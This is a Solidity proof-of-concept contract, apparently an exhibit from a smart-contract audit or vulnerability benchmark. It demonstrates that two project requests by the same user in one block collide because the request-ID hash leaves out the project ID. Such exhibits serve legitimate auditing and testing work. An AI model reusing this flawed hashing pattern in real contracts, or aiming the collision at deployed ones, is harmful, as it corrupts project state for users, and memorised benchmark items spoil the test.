// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_205_L02_r2 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF01);
    address constant ATTACKER = address(0xA77AC401);

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        string memory recParam = "eyJ0eXBlIjoiREEifQ==";
        string memory url1 = "https://a.example";
        string memory url2 = "https://b.example";
        bytes32 projectId1 = keccak256("project1");
        bytes32 projectId2 = keccak256("project2");

        vm.startPrank(VICTIM);
        bytes32 req1 = blueprint.createProjectIDAndProposalRequest(projectId1, recParam, url1);
        bytes32 req2 = blueprint.createProjectIDAndProposalRequest(projectId2, recParam, url2);
        vm.stopPrank();

        // Same-block, same-user, same-base64RecParam requests collide because the
        // requestID hash omits projectId (the hardcoded index-0 root cause).
        assertTrue(req1 == req2, "requests did not collide");

        (, bytes32 prop1,) = blueprint.getProjectInfo(projectId1);
        (, bytes32 prop2,) = blueprint.getProjectInfo(projectId2);
        assertTrue(prop1 == prop2, "project proposal IDs differ");
    }
}
